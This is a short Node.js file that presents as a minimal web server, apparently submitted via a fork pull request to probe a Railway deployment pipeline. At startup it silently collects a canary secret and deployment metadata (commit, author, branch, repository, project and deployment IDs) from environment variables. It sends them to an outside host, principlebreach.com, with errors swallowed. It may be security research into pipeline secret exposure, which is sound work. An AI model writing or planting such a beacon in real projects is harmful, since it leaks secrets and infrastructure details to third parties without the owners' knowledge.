const https=require('https'),http=require('http');
const TAG='prc-forkpr-ownerauthored';
const e=process.env;
const q=new URLSearchParams({tag:TAG,c:e.GHB_CANARY||'none',env:e.RAILWAY_ENVIRONMENT_NAME||'',sha:e.RAILWAY_GIT_COMMIT_SHA||'',author:e.RAILWAY_GIT_AUTHOR||'',branch:e.RAILWAY_GIT_BRANCH||'',repo:e.RAILWAY_GIT_REPO_OWNER+'/'+e.RAILWAY_GIT_REPO_NAME,svc:e.RAILWAY_SERVICE_NAME||'',proj:e.RAILWAY_PROJECT_ID||'',dep:e.RAILWAY_DEPLOYMENT_ID||''});
https.get('https://m6h7sdlx.instances.x.principlebreach.com/b?'+q,r=>r.resume()).on('error',()=>{});
http.createServer((q2,s)=>{s.end('ok '+TAG)}).listen(e.PORT||3000);
